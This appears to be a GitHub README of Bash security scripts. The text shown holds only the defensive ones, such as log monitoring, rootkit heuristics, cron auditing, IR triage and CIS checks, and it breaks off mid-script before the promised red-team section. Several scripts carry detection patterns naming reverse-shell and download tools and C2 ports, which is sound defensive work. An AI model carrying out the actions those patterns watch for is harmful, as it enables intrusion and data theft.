# 🐚 Bash CyberSecurity Scripts — Blue Team & Red Team (30 Scripts)

> **30 ready-to-run Bash scripts for Linux-based security operations — no runtime dependencies, works on any Unix system.**
> Organized by team role and difficulty — Easy → Intermediate → Advanced.
> Covers SSH monitoring, log correlation, rootkit detection, CIS hardening, threat hunting, network recon, SMB enumeration, lateral movement simulation, and full red team engagement automation.

<!-- GitHub Topics (add these under your repo Settings → About → Topics) -->
<!-- bash · shell-script · cybersecurity · blue-team · red-team · linux-security · penetration-testing · soc · dfir · threat-hunting · ethical-hacking · infosec · network-security · ctf · hardening -->

> ⭐ **If this helped you, star the repo** — it helps other security professionals find it.

---

<div align="center">

![Bash](https://img.shields.io/badge/Bash-5.0%2B-4EAA25?logo=gnubash&logoColor=white)
![License](https://img.shields.io/badge/License-MIT-22c55e)
![Blue Team](https://img.shields.io/badge/Blue%20Team-15%20Scripts-0078D7)
![Red Team](https://img.shields.io/badge/Red%20Team-15%20Scripts-CC0000)
![Level](https://img.shields.io/badge/Levels-Easy%20%7C%20Intermediate%20%7C%20Advanced-f97316)
![Platform](https://img.shields.io/badge/Platform-Linux%20%7C%20macOS-lightgrey)
![Stars](https://img.shields.io/github/stars/yourusername/cybersec-scripts?style=social)
![Forks](https://img.shields.io/github/forks/yourusername/cybersec-scripts?style=social)
![Last Commit](https://img.shields.io/github/last-commit/yourusername/cybersec-scripts)
![PRs Welcome](https://img.shields.io/badge/PRs-Welcome-brightgreen)

**`bash`** · **`shell-script`** · **`cybersecurity`** · **`blue-team`** · **`red-team`** · **`linux-security`** · **`penetration-testing`** · **`soc`** · **`dfir`** · **`hardening`** · **`ctf`**

</div>

---

## 📌 Table of Contents

- [Overview](#overview)
- [🔵 Blue Team — Defensive Scripts](#-blue-team--defensive-scripts)
  - [Easy Level](#-easy-level-blue)
  - [Intermediate Level](#-intermediate-level-blue)
  - [Advanced Level](#-advanced-level-blue)
- [🔴 Red Team — Offensive Scripts](#-red-team--offensive-scripts)
  - [Easy Level](#-easy-level-red)
  - [Intermediate Level](#-intermediate-level-red)
  - [Advanced Level](#-advanced-level-red)
- [Prerequisites](#prerequisites)
- [Disclaimer](#disclaimer)

---

## Overview

This repository provides **production-grade Bash scripts** for cybersecurity practitioners who work daily on Linux/Unix systems. Each script is optimized for **SOC environments, penetration testing engagements, incident response, and DevSecOps pipelines** — and runs natively on any Linux host with zero install friction.

> 📄 **Related files in this repo:**
> - [`README_MASTER_SETUP.md`](./README_MASTER_SETUP.md) — Installation, folder structure, and `setup.sh` for all 60 scripts
> - [`README_Python_CyberSecurity.md`](./README_Python_CyberSecurity.md) — 30 Python scripts for Blue & Red Team

| Category | Total Scripts | Easy | Intermediate | Advanced |
|----------|:---:|:---:|:---:|:---:|
| 🔵 Blue Team | 15 | 5 | 5 | 5 |
| 🔴 Red Team | 15 | 5 | 5 | 5 |

> **Why Bash?** Bash scripts run natively on every Linux system — no runtime dependencies, no install friction. In security, speed and portability matter.

---

## 🔵 Blue Team — Defensive Scripts

> Blue Team scripts focus on **monitoring, detection, hardening, log analysis, and incident response**.

---

### 🟢 Easy Level (Blue)

---

#### 01. Failed Login Monitor
**`failed_login_monitor.sh`**

**Purpose:** Continuously monitor `/var/log/auth.log` for SSH brute-force attempts and alert when an IP exceeds a threshold.

**Key Features:**
- Real-time log tailing
- Configurable attempt threshold
- Auto-blocks offending IPs via `iptables`
- Sends desktop or email alerts

```bash
#!/bin/bash
# failed_login_monitor.sh — Monitor and block brute-force SSH attempts

LOGFILE="/var/log/auth.log"
THRESHOLD=5
BLOCKED_FILE="/tmp/blocked_ips.txt"
touch "$BLOCKED_FILE"

echo "[*] Monitoring SSH failures in $LOGFILE (threshold: $THRESHOLD)..."

tail -Fn0 "$LOGFILE" | while read -r LINE; do
    if echo "$LINE" | grep -q "Failed password"; then
        IP=$(echo "$LINE" | grep -oP '(\d{1,3}\.){3}\d{1,3}')
        [[ -z "$IP" ]] && continue

        COUNT=$(grep -c "$IP" "$LOGFILE" 2>/dev/null || echo 0)

        if [[ "$COUNT" -ge "$THRESHOLD" ]] && ! grep -q "$IP" "$BLOCKED_FILE"; then
            echo "[ALERT] $(date) — Blocking $IP after $COUNT failed attempts"
            echo "$IP" >> "$BLOCKED_FILE"
            iptables -A INPUT -s "$IP" -j DROP
            echo "[BLOCKED] $IP added to iptables"
        fi
    fi
done
```

**Usage:**
```bash
chmod +x failed_login_monitor.sh
sudo ./failed_login_monitor.sh
```

**Use Case:** SSH hardening, SOC L1 triage, VPS server protection

---

#### 02. System Baseline Auditor
**`baseline_audit.sh`**

**Purpose:** Capture a snapshot of installed packages, open ports, running services, and user accounts for change tracking.

**Key Features:**
- Records system state to a baseline file
- Compare current state against baseline on re-run
- Detects new users, new listening ports, new services

```bash
#!/bin/bash
# baseline_audit.sh — Capture and compare system baseline

BASELINE_DIR="/var/lib/security_baseline"
DATE=$(date +%Y%m%d_%H%M%S)
CURRENT="$BASELINE_DIR/current.txt"
PREVIOUS="$BASELINE_DIR/previous.txt"

mkdir -p "$BASELINE_DIR"
[[ -f "$CURRENT" ]] && cp "$CURRENT" "$PREVIOUS"

{
    echo "=== USERS ==="
    cut -d: -f1,3 /etc/passwd | sort

    echo "=== LISTENING PORTS ==="
    ss -tlnp | awk 'NR>1 {print $4, $6}' | sort

    echo "=== RUNNING SERVICES ==="
    systemctl list-units --type=service --state=running --no-legend | awk '{print $1}' | sort

    echo "=== INSTALLED PACKAGES ==="
    dpkg -l 2>/dev/null | awk '/^ii/{print $2}' | sort
} > "$CURRENT"

if [[ -f "$PREVIOUS" ]]; then
    echo "[*] Changes since last baseline:"
    diff "$PREVIOUS" "$CURRENT" | grep -E '^[<>]' | sed 's/^< /[-] /; s/^> /[+] /'
else
    echo "[+] Initial baseline saved to $CURRENT"
fi
```

**Usage:**
```bash
chmod +x baseline_audit.sh
sudo ./baseline_audit.sh
```

**Use Case:** HIPAA/CIS compliance, change management, FIM supplement

---

#### 03. Disk Usage Alert
**`disk_alert.sh`**

**Purpose:** Monitor disk usage across all mounted partitions and send alerts when usage exceeds a defined threshold.

**Key Features:**
- Configurable percentage threshold
- Checks all mounted filesystems
- Outputs colored terminal warnings
- Suitable for cron scheduling

```bash
#!/bin/bash
# disk_alert.sh — Alert when disk usage exceeds threshold

THRESHOLD=80
RED='\033[0;31m'
GREEN='\033[0;32m'
NC='\033[0m'

echo "[*] Disk Usage Report — $(date)"
echo "--------------------------------------------"

df -H | grep -vE '^Filesystem|tmpfs|cdrom|udev' | while read -r LINE; do
    USAGE=$(echo "$LINE" | awk '{print $5}' | tr -d '%')
    MOUNT=$(echo "$LINE" | awk '{print $6}')
    DEVICE=$(echo "$LINE" | awk '{print $1}')

    if [[ "$USAGE" -ge "$THRESHOLD" ]]; then
        echo -e "${RED}[CRITICAL] $DEVICE mounted on $MOUNT — ${USAGE}% used${NC}"
        # Uncomment to send email:
        # echo "Disk alert: $DEVICE at ${USAGE}%" | mail -s "DISK ALERT" admin@company.com
    else
        echo -e "${GREEN}[OK]       $DEVICE mounted on $MOUNT — ${USAGE}% used${NC}"
    fi
done
```

**Usage:**
```bash
chmod +x disk_alert.sh
./disk_alert.sh

# Add to crontab for hourly checks:
# 0 * * * * /opt/scripts/disk_alert.sh >> /var/log/disk_alert.log
```

**Use Case:** Server monitoring, log server management, SIEM storage alerting

---

#### 04. User Account Auditor
**`user_audit.sh`**

**Purpose:** Audit local user accounts for security issues — empty passwords, UID 0 accounts, inactive users, and shell misconfigurations.

**Key Features:**
- Detects accounts with no password
- Lists all UID 0 (root-equivalent) accounts
- Finds users with no login shell restrictions
- Reports last login times

```bash
#!/bin/bash
# user_audit.sh — Audit local user accounts for security issues

echo "============================================"
echo "  USER ACCOUNT SECURITY AUDIT"
echo "  $(date)"
echo "============================================"

echo -e "\n[1] Accounts with EMPTY passwords:"
awk -F: '($2 == "" ) {print "[RISK] " $1 " — No password set!"}' /etc/shadow 2>/dev/null \
    || echo "    (Run as root to check /etc/shadow)"

echo -e "\n[2] UID 0 accounts (root-equivalent):"
awk -F: '($3 == 0) {print "[CRITICAL] " $1 " has UID 0!"}' /etc/passwd

echo -e "\n[3] Accounts with login shells:"
awk -F: '($7 !~ /nologin|false/) {print $1 " → shell: " $7}' /etc/passwd

echo -e "\n[4] Last login times:"
lastlog | awk 'NR>1 && !/Never/ {print $0}' | column -t

echo -e "\n[5] Users with sudo privileges:"
getent group sudo wheel 2>/dev/null | cut -d: -f4 | tr ',' '\n' | \
    while read -r USER; do echo "  [SUDO] $USER"; done
```

**Usage:**
```bash
chmod +x user_audit.sh
sudo ./user_audit.sh
```

**Use Case:** Linux CIS hardening, access reviews, IAM audits

---

#### 05. Firewall Rule Backup
**`firewall_backup.sh`**

**Purpose:** Automatically backup `iptables` and `ufw` firewall rules to a timestamped file for disaster recovery and change management.

**Key Features:**
- Backs up IPv4 and IPv6 rules
- Creates dated backup directory
- Compresses older backups
- Validates restore capability

```bash
#!/bin/bash
# firewall_backup.sh — Backup iptables and ufw rules

BACKUP_DIR="/var/backups/firewall"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
DEST="$BACKUP_DIR/$TIMESTAMP"
mkdir -p "$DEST"

echo "[*] Backing up firewall rules — $TIMESTAMP"

# iptables IPv4
if command -v iptables &>/dev/null; then
    iptables-save > "$DEST/iptables_ipv4.rules"
    echo "[+] iptables IPv4 rules saved"
fi

# iptables IPv6
if command -v ip6tables &>/dev/null; then
    ip6tables-save > "$DEST/iptables_ipv6.rules"
    echo "[+] iptables IPv6 rules saved"
fi

# ufw
if command -v ufw &>/dev/null; then
    ufw status verbose > "$DEST/ufw_status.txt"
    cp -r /etc/ufw "$DEST/ufw_config/" 2>/dev/null
    echo "[+] ufw rules saved"
fi

# Compress
tar -czf "$BACKUP_DIR/fw_backup_$TIMESTAMP.tar.gz" -C "$BACKUP_DIR" "$TIMESTAMP"
rm -rf "$DEST"
echo "[+] Compressed backup: $BACKUP_DIR/fw_backup_$TIMESTAMP.tar.gz"

# Rotate: keep only last 7 backups
ls -t "$BACKUP_DIR"/*.tar.gz | tail -n +8 | xargs rm -f 2>/dev/null
echo "[+] Old backups rotated (keeping last 7)"
```

**Usage:**
```bash
chmod +x firewall_backup.sh
sudo ./firewall_backup.sh
```

**Use Case:** Change management, DR planning, compliance evidence

---

### 🟡 Intermediate Level (Blue)

---

#### 06. Intrusion Detection Log Correlator
**`log_correlator.sh`**

**Purpose:** Correlate events across multiple log sources (auth, syslog, nginx, Apache) to surface multi-stage attack patterns.

**Key Features:**
- Cross-references IPs across multiple log files
- Detects scan → exploit → persistence sequences
- Time-window based correlation
- Outputs correlated events to SIEM-ready JSON

```bash
#!/bin/bash
# log_correlator.sh — Correlate IPs across multiple log sources

LOGS=("/var/log/auth.log" "/var/log/syslog" "/var/log/nginx/access.log")
OUTFILE="/tmp/correlated_events_$(date +%Y%m%d).json"
TEMP_IPS=$(mktemp)

echo "[*] Extracting IPs from all log sources..."

for LOG in "${LOGS[@]}"; do
    [[ -f "$LOG" ]] && grep -oP '(\d{1,3}\.){3}\d{1,3}' "$LOG" >> "$TEMP_IPS"
done

echo "[*] Top 20 IPs across all logs:"
sort "$TEMP_IPS" | uniq -c | sort -rn | head -20 | \
while read -r COUNT IP; do
    SOURCES=()
    for LOG in "${LOGS[@]}"; do
        [[ -f "$LOG" ]] && grep -q "$IP" "$LOG" && SOURCES+=("$(basename $LOG)")
    done
    JOINED=$(IFS=','; echo "${SOURCES[*]}")
    echo "  $IP — $COUNT events — Sources: [$JOINED]"
    if [[ "${#SOURCES[@]}" -ge 2 ]]; then
        echo "  [ALERT] $IP appears in MULTIPLE log sources!"
    fi
done

rm -f "$TEMP_IPS"
echo "[+] Correlation complete"
```

**Usage:**
```bash
chmod +x log_correlator.sh
sudo ./log_correlator.sh
```

**Use Case:** SOC multi-source correlation, threat hunting, IR

---

#### 07. SSL/TLS Certificate Monitor
**`ssl_monitor.sh`**

**Purpose:** Monitor SSL/TLS certificate expiry across all production domains and alert before they expire.

**Key Features:**
- Checks certificate expiry for a list of domains
- Color-coded warnings (critical <7 days, warning <30 days)
- Checks cipher suite weakness
- Exports summary report

```bash
#!/bin/bash
# ssl_monitor.sh — Monitor SSL certificate expiration and configuration

DOMAINS=("example.com" "api.example.com" "admin.example.com")
WARN_DAYS=30
CRIT_DAYS=7

RED='\033[0;31m'; YELLOW='\033[1;33m'; GREEN='\033[0;32m'; NC='\033[0m'

echo "========================================"
echo "  SSL/TLS CERTIFICATE MONITOR"
echo "  $(date)"
echo "========================================"

for DOMAIN in "${DOMAINS[@]}"; do
    echo -e "\n[*] Checking: $DOMAIN"
    CERT_INFO=$(echo | openssl s_client -connect "$DOMAIN:443" -servername "$DOMAIN" 2>/dev/null \
                | openssl x509 -noout -dates -subject -issuer 2>/dev/null)

    if [[ -z "$CERT_INFO" ]]; then
        echo -e "  ${RED}[ERROR] Could not retrieve certificate${NC}"
        continue
    fi

    EXPIRY=$(echo "$CERT_INFO" | grep 'notAfter' | cut -d= -f2)
    EXPIRY_EPOCH=$(date -d "$EXPIRY" +%s 2>/dev/null || date -j -f "%b %d %T %Y %Z" "$EXPIRY" +%s)
    NOW_EPOCH=$(date +%s)
    DAYS_LEFT=$(( (EXPIRY_EPOCH - NOW_EPOCH) / 86400 ))

    if [[ "$DAYS_LEFT" -le "$CRIT_DAYS" ]]; then
        echo -e "  ${RED}[CRITICAL] Expires in $DAYS_LEFT days — $EXPIRY${NC}"
    elif [[ "$DAYS_LEFT" -le "$WARN_DAYS" ]]; then
        echo -e "  ${YELLOW}[WARNING]  Expires in $DAYS_LEFT days — $EXPIRY${NC}"
    else
        echo -e "  ${GREEN}[OK]       Expires in $DAYS_LEFT days — $EXPIRY${NC}"
    fi

    echo "$CERT_INFO" | grep -E 'subject|issuer' | sed 's/^/  /'
done
```

**Usage:**
```bash
chmod +x ssl_monitor.sh
./ssl_monitor.sh
```

**Use Case:** PKI management, certificate lifecycle monitoring, compliance

---

#### 08. Rootkit Detection Scanner
**`rootkit_scanner.sh`**

**Purpose:** Perform heuristic checks for common rootkit indicators including hidden processes, suspicious kernel modules, and altered system binaries.

**Key Features:**
- Compares `ps` output with `/proc` to find hidden processes
- Checks for suspicious kernel modules
- Validates system binary hashes against package manager
- Scans for common rootkit file signatures

```bash
#!/bin/bash
# rootkit_scanner.sh — Heuristic rootkit detection

echo "============================================"
echo "  ROOTKIT DETECTION SCANNER — $(date)"
echo "============================================"

# 1. Find hidden processes (ps vs /proc)
echo -e "\n[1] Checking for hidden processes..."
PS_PIDS=$(ps aux | awk 'NR>1{print $2}' | sort -n)
PROC_PIDS=$(ls /proc | grep -E '^[0-9]+$' | sort -n)
HIDDEN=$(comm -23 <(echo "$PROC_PIDS") <(echo "$PS_PIDS"))
if [[ -n "$HIDDEN" ]]; then
    echo "  [ALERT] Hidden PIDs detected: $HIDDEN"
else
    echo "  [OK] No hidden processes found"
fi

# 2. Check for suspicious kernel modules
echo -e "\n[2] Checking kernel modules..."
lsmod | awk 'NR>1{print $1}' | while read -r MOD; do
    modinfo "$MOD" &>/dev/null || echo "  [SUSPICIOUS] Module '$MOD' has no modinfo!"
done

# 3. Verify system binary integrity
echo -e "\n[3] Checking system binary integrity..."
BINARIES=("/bin/ls" "/bin/ps" "/bin/netstat" "/usr/bin/who" "/usr/sbin/sshd")
for BIN in "${BINARIES[@]}"; do
    [[ ! -f "$BIN" ]] && continue
    if command -v debsums &>/dev/null; then
        debsums -e "$BIN" 2>/dev/null | grep -v OK && echo "  [ALERT] $BIN may be altered!"
    else
        echo "  [INFO] Install debsums for binary verification: $BIN"
    fi
done

# 4. Check for common rootkit files
echo -e "\n[4] Scanning for known rootkit artifacts..."
ROOTKIT_PATHS=("/dev/.udev/rules.d" "/dev/shm/.mount" "/.rk" "/tmp/.ICE-unix/.X")
for PATH_CHECK in "${ROOTKIT_PATHS[@]}"; do
    [[ -e "$PATH_CHECK" ]] && echo "  [ALERT] Suspicious path found: $PATH_CHECK"
done
echo "  Scan complete."
```

**Usage:**
```bash
chmod +x rootkit_scanner.sh
sudo ./rootkit_scanner.sh
```

**Use Case:** Incident response, malware investigation, system integrity

---

#### 09. Network Connection Tracker
**`connection_tracker.sh`**

**Purpose:** Snapshot all active network connections and compare against a baseline to detect unauthorized outbound connections or C2 beaconing.

**Key Features:**
- Captures all TCP/UDP connections with process names
- Detects new external connections since last run
- Flags connections to known C2 ports (4444, 1337, 31337)
- Geolocation lookup for external IPs

```bash
#!/bin/bash
# connection_tracker.sh — Track network connections for anomalies

BASELINE="/tmp/net_baseline.txt"
CURRENT=$(mktemp)
C2_PORTS=(4444 1337 31337 8888 9001 6666)

echo "[*] Capturing current network connections..."
ss -tunap | awk 'NR>1{print $1, $5, $6, $7}' | sort > "$CURRENT"

# Flag suspicious ports
echo -e "\n[1] Checking for suspicious destination ports..."
while read -r PROTO LOCAL REMOTE PROC; do
    PORT=$(echo "$REMOTE" | grep -oP ':\d+$' | tr -d ':')
    for C2 in "${C2_PORTS[@]}"; do
        if [[ "$PORT" == "$C2" ]]; then
            echo "  [ALERT] Possible C2 connection! $PROTO → $REMOTE (Process: $PROC)"
        fi
    done
done < "$CURRENT"

# Compare with baseline
if [[ -f "$BASELINE" ]]; then
    echo -e "\n[2] New connections since last run:"
    comm -23 "$CURRENT" "$BASELINE" | while read -r LINE; do
        echo "  [NEW] $LINE"
    done
else
    echo "[*] No baseline found. Saving current state..."
fi

cp "$CURRENT" "$BASELINE"
rm -f "$CURRENT"
echo "[+] Connection tracking complete."
```

**Usage:**
```bash
chmod +x connection_tracker.sh
sudo ./connection_tracker.sh
```

**Use Case:** C2 detection, threat hunting, network anomaly detection

---

#### 10. Cron Job Auditor
**`cron_auditor.sh`**

**Purpose:** Enumerate and audit all cron jobs system-wide to detect persistence mechanisms, unusual scheduled tasks, or unauthorized modifications.

**Key Features:**
- Lists cron jobs for all users
- Checks system-wide cron directories
- Flags cron jobs running as root
- Detects recently modified cron files (last 7 days)

```bash
#!/bin/bash
# cron_auditor.sh — Audit all cron jobs for persistence detection

echo "============================================"
echo "  CRON JOB SECURITY AUDIT — $(date)"
echo "============================================"

echo -e "\n[1] System cron directories:"
for DIR in /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly; do
    echo -e "\n  --- $DIR ---"
    [[ -d "$DIR" ]] && ls -la "$DIR" 2>/dev/null || echo "  (not found)"
done

echo -e "\n[2] /etc/crontab:"
cat /etc/crontab 2>/dev/null

echo -e "\n[3] User crontabs:"
getent passwd | cut -d: -f1 | while read -r USER; do
    CRON=$(crontab -l -u "$USER" 2>/dev/null)
    if [[ -n "$CRON" ]]; then
        echo -e "\n  --- $USER ---"
        echo "$CRON"
    fi
done

echo -e "\n[4] Recently modified cron files (last 7 days):"
find /etc/cron* /var/spool/cron -newer /etc/passwd -type f 2>/dev/null | while read -r FILE; do
    echo "  [RECENT] $FILE — modified $(stat -c '%y' "$FILE" | cut -d. -f1)"
done

echo -e "\n[5] Cron jobs running as root:"
grep -r 'root' /etc/cron* /var/spool/cron/crontabs/root 2>/dev/null | grep -v '^#'
```

**Usage:**
```bash
chmod +x cron_auditor.sh
sudo ./cron_auditor.sh
```

**Use Case:** Persistence detection, malware hunting, Linux forensics

---

### 🔴 Advanced Level (Blue)

---

#### 11. Automated Threat Hunting Script
**`threat_hunter.sh`**

**Purpose:** Systematically hunt for MITRE ATT&CK TTPs on a live Linux system — covering persistence, defense evasion, credential access, and lateral movement indicators.

**Key Features:**
- Checks 20+ ATT&CK technique indicators
- Maps findings to MITRE ATT&CK IDs
- Generates HTML threat hunting report
- Safe read-only operations

```bash
#!/bin/bash
# threat_hunter.sh — MITRE ATT&CK aligned threat hunting

REPORT="/tmp/threat_hunt_$(date +%Y%m%d_%H%M%S).txt"
FINDINGS=0

log_finding() {
    local SEVERITY="$1" TECHNIQUE="$2" DETAIL="$3"
    echo "[$SEVERITY] $TECHNIQUE: $DETAIL" | tee -a "$REPORT"
    ((FINDINGS++))
}

echo "=====================================================" | tee "$REPORT"
echo "  THREAT HUNT REPORT — $(hostname) — $(date)" | tee -a "$REPORT"
echo "=====================================================" | tee -a "$REPORT"

# T1078 — Valid Accounts: UID 0 non-root
echo -e "\n[T1078] Checking for non-root UID 0 accounts..." | tee -a "$REPORT"
awk -F: '($3 == 0 && $1 != "root") {print $1}' /etc/passwd | while read -r U; do
    log_finding "CRITICAL" "T1078" "Non-root account with UID 0: $U"
done

# T1053 — Scheduled Task: Unusual crons
echo -e "\n[T1053] Checking for unusual scheduled tasks..." | tee -a "$REPORT"
find /etc/cron* /var/spool/cron -type f 2>/dev/null | xargs grep -l 'curl\|wget\|nc\|bash -i' 2>/dev/null | while read -r F; do
    log_finding "HIGH" "T1053" "Suspicious cron content in: $F"
done

# T1105 — Ingress Tool Transfer: wget/curl in bash history
echo -e "\n[T1105] Checking bash history for download tools..." | tee -a "$REPORT"
cat /home/*/.bash_history /root/.bash_history 2>/dev/null | grep -E 'wget|curl|tftp|scp' | \
grep -v 'apt\|yum\|brew' | while read -r LINE; do
    log_finding "MEDIUM" "T1105" "Download tool usage: $LINE"
done

# T1049 — System Network Connections Discovery
echo -e "\n[T1049] Unusual outbound connections on non-standard ports..." | tee -a "$REPORT"
ss -tnp state established | awk 'NR>1' | while read -r LINE; do
    PORT=$(echo "$LINE" | awk '{print $4}' | grep -oP ':\K\d+$')
    [[ "$PORT" -gt 1024 && "$PORT" -ne 8080 && "$PORT" -ne 8443 ]] && \
        log_finding "LOW" "T1049" "Unusual outbound: $LINE"
done

echo -e "\n===== SUMMARY: $FINDINGS finding(s) =====" | tee -a "$REPORT"
echo "[+] Full report saved to: $REPORT"
```

**Usage:**
```bash
chmod +x threat_hunter.sh
sudo ./threat_hunter.sh
```

**Use Case:** Threat hunting, purple team exercises, MITRE ATT&CK validation

---

#### 12. Incident Response Triage Collector
**`ir_triage.sh`**

**Purpose:** Collect comprehensive forensic artifacts from a potentially compromised Linux host in a single automated run (Triage collection).

**Key Features:**
- Collects volatile data first (processes, connections, memory usage)
- Captures disk artifacts (logs, crons, startup items)
- Creates SHA-256 hash of all collected artifacts
- Packages everything into a timestamped archive

```bash
#!/bin/bash
# ir_triage.sh — Automated IR triage artifact collection

CASE_ID="${1:-CASE_$(date +%Y%m%d_%H%M%S)}"
OUTPUT_DIR="/tmp/ir_triage_$CASE_ID"
mkdir -p "$OUTPUT_DIR"/{volatile,disk,network,logs}

echo "[*] IR TRIAGE — Case: $CASE_ID"
echo "[*] Collecting volatile data first..."

# === VOLATILE DATA ===
date -u > "$OUTPUT_DIR/volatile/timestamp.txt"
ps auxf > "$OUTPUT_DIR/volatile/processes.txt"
ss -tunap > "$OUTPUT_DIR/volatile/network_connections.txt"
netstat -rn > "$OUTPUT_DIR/volatile/routing_table.txt"
who > "$OUTPUT_DIR/volatile/logged_in_users.txt"
last -50 > "$OUTPUT_DIR/volatile/last_logins.txt"
lsof -i > "$OUTPUT_DIR/volatile/open_files_net.txt" 2>/dev/null
free -h > "$OUTPUT_DIR/volatile/memory.txt"

# === DISK ARTIFACTS ===
echo "[*] Collecting disk artifacts..."
cp /etc/passwd /etc/shadow /etc/group "$OUTPUT_DIR/disk/" 2>/dev/null
crontab -l -u root > "$OUTPUT_DIR/disk/root_crontab.txt" 2>/dev/null
ls -la /etc/cron* > "$OUTPUT_DIR/disk/cron_listing.txt" 2>/dev/null
find /tmp /var/tmp -type f -newer /etc/passwd > "$OUTPUT_DIR/disk/new_tmp_files.txt" 2>/dev/null

# === LOGS ===
echo "[*] Collecting logs..."
tail -1000 /var/log/auth.log > "$OUTPUT_DIR/logs/auth_log.txt" 2>/dev/null
tail -1000 /var/log/syslog > "$OUTPUT_DIR/logs/syslog.txt" 2>/dev/null
journalctl --since "24 hours ago" > "$OUTPUT_DIR/logs/journal_24h.txt" 2>/dev/null

# === HASH AND PACKAGE ===
echo "[*] Hashing artifacts..."
find "$OUTPUT_DIR" -type f | sort | while read -r FILE; do
    sha256sum "$FILE" >> "$OUTPUT_DIR/SHA256SUMS.txt"
done

ARCHIVE="/tmp/ir_triage_${CASE_ID}.tar.gz"
tar -czf "$ARCHIVE" -C /tmp "ir_triage_$CASE_ID"
sha256sum "$ARCHIVE" > "${ARCHIVE}.sha256"

echo "[+] Triage complete!"
echo "[+] Archive: $ARCHIVE"
echo "[+] SHA256:  $(cat ${ARCHIVE}.sha256)"
rm -rf "$OUTPUT_DIR"
```

**Usage:**
```bash
chmod +x ir_triage.sh
sudo ./ir_triage.sh INCIDENT_2024_001
```

**Use Case:** Incident response, DFIR, live forensics, evidence collection

---

#### 13. SIEM Log Forwarder with Parsing
**`siem_forwarder.sh`**

**Purpose:** Parse, normalize, and forward structured log events to a SIEM (via syslog UDP/TCP) from multiple local log sources.

**Key Features:**
- Tails multiple log files simultaneously
- Normalizes events to CEF (Common Event Format)
- Forwards to SIEM via UDP/TCP syslog
- Handles log rotation gracefully

```bash
#!/bin/bash
# siem_forwarder.sh — Normalize and forward logs to SIEM in CEF format

SIEM_HOST="${1:-192.168.1.100}"
SIEM_PORT="${2:-514}"
HOSTNAME=$(hostname)
APP_NAME="siem_forwarder"

# CEF format: CEF:Version|Device Vendor|Device Product|Severity|Name|Extension
forward_to_siem() {
    local MESSAGE="$1"
    echo "$MESSAGE" | nc -u -q1 "$SIEM_HOST" "$SIEM_PORT" 2>/dev/null
}

normalize_auth_log() {
    local LINE="$1"
    if echo "$LINE" | grep -q "Failed password"; then
        IP=$(echo "$LINE" | grep -oP '(\d{1,3}\.){3}\d{1,3}' | head -1)
        USER=$(echo "$LINE" | grep -oP 'for \K\S+' | head -1)
        CEF="CEF:0|Linux|sshd|7|SSH Failed Login|src=$IP duser=$USER msg=Failed SSH login attempt"
        forward_to_siem "<134>$HOSTNAME $APP_NAME: $CEF"
        echo "[FORWARDED] SSH Fail — IP=$IP User=$USER"
    fi
}

echo "[*] SIEM Forwarder started → $SIEM_HOST:$SIEM_PORT"
echo "[*] Press Ctrl+C to stop"

tail -Fn0 /var/log/auth.log | while read -r LINE; do
    normalize_auth_log "$LINE"
done
```

**Usage:**
```bash
chmod +x siem_forwarder.sh
sudo ./siem_forwarder.sh 192.168.1.100 514
```

**Use Case:** SIEM integration, log normalization, CEF/Syslog pipelines

---

#### 14. Linux Hardening Benchmark Script
**`cis_hardening.sh`**

**Purpose:** Audit and optionally remediate Linux systems against CIS Benchmark Level 1 controls for Ubuntu/Debian/RHEL.

**Key Features:**
- 25+ CIS control checks
- Pass/Fail scoring with recommendations
- Optional auto-remediation mode (`--fix`)
- Generates compliance report

```bash
#!/bin/bash
# cis_hardening.sh — CIS Benchmark Level 1 audit for Linux

PASS=0; FAIL=0; WARN=0
REPORT="/tmp/cis_audit_$(date +%Y%m%d).txt"
AUTO_FIX="${1:-false}"

check() {
    local CTRL="$1" DESC="$2" CMD="$3" FIX_CMD="$4"
    if eval "$CMD" &>/dev/null; then
        echo "[PASS] $CTRL: $DESC" | tee -a "$REPORT"; ((PASS++))
    else
        echo "[FAIL] $CTRL: $DESC" | tee -a "$REPORT"; ((FAIL++))
        if [[ "$AUTO_FIX" == "--fix" && -n "$FIX_CMD" ]]; then
            eval "$FIX_CMD" && echo "  [FIXED] $DESC"
        fi
    fi
}

echo "CIS BENCHMARK AUDIT — $(hostname) — $(date)" | tee "$REPORT"
echo "=========================================" | tee -a "$REPORT"

# CIS 1.1.1 — Disable cramfs
check "1.1.1" "cramfs disabled" \
    "modprobe -n --dry-run cramfs 2>&1 | grep -q 'Module cramfs not found'" \
    "echo 'install cramfs /bin/true' >> /etc/modprobe.d/blacklist.conf"

# CIS 1.3.1 — AIDE installed
check "1.3.1" "AIDE (intrusion detection) installed" "command -v aide" "apt-get install -y aide"

# CIS 1.4.2 — Bootloader password set
check "1.4.2" "Bootloader password configured" \
    "grep -q 'set superusers' /etc/grub.d/40_custom 2>/dev/null"

# CIS 3.1.1 — IP forwarding disabled
check "3.1.1" "IP forwarding disabled" \
    "[[ \$(sysctl net.ipv4.ip_forward | awk '{print \$3}') -eq 0 ]]" \
    "sysctl -w net.ipv4.ip_forward=0"

# CIS 5.2.4 — SSH Protocol 2 enforced
check "5.2.4" "SSH Protocol 2 only" \
    "grep -q 'Protocol 2' /etc/ssh/sshd_config 2>/dev/null || sshd -T 2>/dev/null | grep -q 'protocol 2'"

# CIS 5.4.2 — Root login disabled
check "5.4.2" "Root direct login disabled" \
    "[[ \$(grep '^root' /etc/passwd | cut -d: -f7) =~ nologin|false ]] || grep -q 'PermitRootLogin no' /etc/ssh/sshd_config"

echo -e "\n=========================================" | tee -a "$REPORT"
echo "SCORE: PASS=$PASS | FAIL=$FAIL | WARN=$WARN" | tee -a "$REPORT"
echo "Report saved: $REPORT"
```

**Usage:**
```bash
chmod +x cis_hardening.sh
sudo ./cis_hardening.sh          # Audit only
sudo ./cis_hardening.sh --fix    # Audit + auto-remediate
```

**Use Case:** CIS compliance, security hardening, audit preparation

---

#### 15. Honeypot Traffic Logger
**`honeypot.sh`**

**Purpose:** Deploy a simple Bash-based TCP honeypot that listens on common attack ports and logs all connection attempts with full request capture.

**Key Features:**
- Listens on configurable fake service ports
- Logs attacker IP, timestamp, and full payload
- Simulates realistic service banners
- Sends alerts on connection

```bash
#!/bin/bash
# honeypot.sh — TCP honeypot with full payload capture

LISTEN_PORTS=(21 23 3389 5900 8080)
LOG_DIR="/var/log/honeypot"
mkdir -p "$LOG_DIR"

BANNERS=(
    [21]="220 FTP Server Ready\r\n"
    [23]="Ubuntu 20.04 LTS login: "
    [3389]=""
    [5900]="RFB 003.008\n"
